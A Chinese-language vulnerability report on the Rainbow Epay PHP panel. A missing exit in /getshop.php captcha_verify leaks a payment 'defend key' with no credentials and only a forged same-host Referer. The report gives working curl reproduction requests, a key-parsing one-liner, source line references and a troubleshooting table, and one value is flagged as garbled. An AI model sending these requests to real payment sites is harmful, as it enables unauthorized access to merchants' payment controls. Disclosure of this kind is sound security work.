# 易支付 /getshop.php captcha_verify 校验失败缺 exit：零凭据回吐 defend key

## 0. 一句话

`/getshop.php?act=captcha_verify` 在 geetest 校验失败分支只 `echo` 失败 JSON、**没有 `exit`/`die`**，控制流继续下落，把 `{"code":0,"key":time().getDefendKey($pid,$trade_no).rand()}` 一并回吐。`getDefendKey()` 即 `md5(SYS_KEY.$pid.'_'.$trade_no.SYS_KEY)`，`Pay.php` 用 `substr($defend_result,10,32)` 与它比较来决定是否弹出 `pay_verify` 滑块页 —— 支付前门控的比对材料被零凭据泄露。

> 边界先行：**拿到 key 是实测**；「把 key 作为 `__defend` 提交可跳过滑块并推进支付」是源码推断，未做运行时验证。报告必须分开写，不要超卖。

## 1. 前置条件

- 目标为彩虹易支付（epay）系 PHP 面板，`/getshop.php` 可达。
- 零 Cookie / 零账号 / 零 Authorization。
- 必须带**同域** `Referer`：`checkRefererHost()` 只比对 `parse_url(Referer)['host'] === HTTP_HOST`，路径与内容可任意伪造；无 Referer 或异域均被 12B `{"code":403}` 拦下。
- 一个**已确认存在**的商户 `pid`（本实例实测 1000、1001）；`trade_no` 传任意字符串即可，无需真实订单（本实例格式为 `BB`+日期+随机段，如 `BB20261112070444CCC4675E`）。
- 参数必须放 **POST body**（源码 L12-13 只读 `$_POST`）。
- `curl -sS -k --noproxy '*'` 直连，串行间隔 ≥2–3s。**走代理会导致响应被改写，出现假阴性/假 403。**

## 2. 复现请求

```bash
H='https://<epay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PID=1000
TNO='BB20261112070444CCC4675E'

# 0) 阴性对照：无 Referer → 期望 200 / 12B {"code":403}
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify&pid=$PID&trade_no=$TNO"

# 1) 阴性对照：异域 Referer → 期望仍 200 / 12B {"code":403}（证明按 host 比对）
curl -sS -k --noproxy '*' -A "$UA" -H 'Referer: https://evil.example/x' \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify&pid=$PID&trade_no=$TNO"

# 2) 阳性：同域 Referer + POST body → 触发 fail-open
curl -sS -k --noproxy '*' -A "$UA" \
  -H "Referer: $H/user/login.php" -H "Origin: $H" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "pid=$PID&trade_no=$TNO" \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify"
```

命中响应形如（**两段拼接 JSON，不是合法单 JSON**）：

```
{"code":-1,"msg":"验证失败，请重新验证"}{"code":0,"key":"<10位time><32位md5><6位rand>"}
```

## 3. 判据（逐条都能独立证伪）

1. 无 Referer → `200 / 12B / {"code":403}`；异域 Referer 同样 12B 403。
2. 同域 Referer + POST → `200 / 147B`，body 出现**第二个 JSON 对象**。正常失败分支不可能继续输出业务 key，这就是缺 `exit` 的直接证据。
3. 第二段 `key` 结构为 `^\d{10}[0-9a-f]{32}\d{6}$`（48 字符 = 10 位 `time()` + 32 位 md5 + 6 位 `rand(111111,999999)`）。
4. 同参重放：`time` 段与 `rand` 段逐枪变化，中间 32 位段**恒定** → 排除随机噪声。
5. 确定性对照（同实例 task#203 实测）：

| 变更 | 参数 | 32 位 md5 段 |
|---|---|---|
| 基线 | pid=1000, trade_no=BB20261112070444CCC4675E | 材料记录为 `control channel5358090974b0d936d81a36adb085ca`（疑似平台脱敏/转录噪声，仅作同实例指纹参考，复测以回包为准）；同参两发恒定 |
| 换 trade_no | pid=1000, trade_no=BB20261112079999ZZZ0001 | `0a35f0028646d5d71ed22f24a9e56fbf` |
| 换 pid | pid=1001, trade_no 保持基线 | `56408a286e79baab470c597985f895aa` |

   三者互不相同且各自可复现，符合 `getDefendKey($pid,$trade_no)=md5(SYS_KEY.$pid.'_'.$trade_no.SYS_KEY)`；一旦 SYS_KEY 经配置泄露/备份/源码落到手，可离线复算任意订单的 `__defend`。
6. **跨部署不可搬运**：不同实例的 SYS_KEY 独立，相同 `pid`/`trade_no` 回吐的 md5 逐字符不同。不要拿别的部署的 md5 来套本域。

解析脚本：

```bash
python3 -c "import re,sys;b=sys.stdin.buffer.read();m=re.search(rb'\"key\":\"(\d{10})([0-9a-f]{32})(\d{6})\"',b);print(m.groups() if m else 'NO-KEY')"
```

## 4. 源码链路

| 位置 | 关键代码/行为 |
|---|---|
| `getshop.php:8` | `if(!checkRefererHost())exit('{"code":403}');` |
| `getshop.php:11-13` | `case 'captcha_verify': $pid=$_POST['pid']; $trade_no=$_POST['trade_no'];` |
| `getshop.php:14` | 缺参 `exit(json_encode(['code'=>-1,'msg'=>'参数不完整']))` |
| `getshop.php:15` | `$captcha_result = verify_captcha4();` |
| `getshop.php:16-18` | `if($captcha_result !== true){ echo json_encode(['code'=>-1,'msg'=>'验证失败，请重新验证']); }` ← **缺 exit** |
| `getshop.php:19-20` | `$key = time().getDefendKey($pid,$trade_no).rand(111111,999999); echo json_encode(['code'=>0,'key'=>$key]);` |
| `functions.php:920-926` | `checkRefererHost()` 仅比较 `parse_url(Referer)['host'] === HTTP_HOST` |
| `functions.php:1191-1205` | `verify_captcha4()` 缺 `captcha_id/lot_number/pass_token/gen_time/captcha_output` 时 `return false`，确认是真实失败分支 |
| `includes/lib/api/Pay.php:130-133` | `$defend_key=getDefendKey($pid,$out_trade_no); if(empty($defend_result)||$defend_key!==substr($defend_result,10,32)) showPayVerifyPage(...);` |

`substr($defend_result,10,32)` 正好跳过 10 位 time、取出 32 位 md5，与响应 `key` 结构严格对应。

## 5. 为什么别处不是（全仓 fail-open 审计结论）

按「if 块内有输出且块内无 `exit`/`die`/`return`」扫 642 个 PHP，得 69 处候选，逐个人工判定后**唯一零鉴权可达的真 fail-open 就是 `getshop.php:16`**。其余为误报：`cron.php` 的 if/else 正常配对（脚本未匹配 else）、`api.php` 各校验点均为 `exit(json_encode(...))`、`submit2.php`/`cashier.php`/`paypage/*` 失败路径走 `sysmsg()`/`showmsg()`（两函数末尾均带 exit）、`wework.php` 输出在 catch 内其后无 sink、其余为前端 JS/调试开关/后台页。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 只有 12B `{"code":403}` | 没带 Referer，或 Referer 域与 `HTTP_HOST` 不一致（含 www/端口差异） |
| 异域 Referer 反而放行 | 该实例已修 `checkRefererHost` 或被前置代理改写；以「无 Referer」负控为准 |
| 只有第一段 JSON | 实例已补 `exit`，或 act 名/参数不对；参数改放 POST body 再试 |
| key 长度/结构对不上 | 版本结构变了；用宽松正则抓 `"key":"..."` 再核对 10+32+6 |
| 32 位每次都变 | `pid`/`trade_no` 传错，或该部署 SYS_KEY 动态；核对参数与实例 |
| 用不存在的 pid | 可能走不到该分支；先用已确认存在的商户 pid |
| 请求超时/000/TLS EOF | 走了代理，响应被改写；必须 `--noproxy '*'` 直连 |

## 7. 边界

- 已证：fail-open 控制流成立、defend key 可零凭据获取（仅需可伪造的同域 Referer）、输入变化时严格按 `md5(SYS_KEY.pid_trade_no.SYS_KEY)` 派生、同参稳定、跨部署不通用。
- 未证：把该 key 作为 `__defend` 提交能否真正跳过 `pay_verify` 滑块并推进支付（仅源码判据）。本轮全程未建单、未支付、未提交 `__defend`。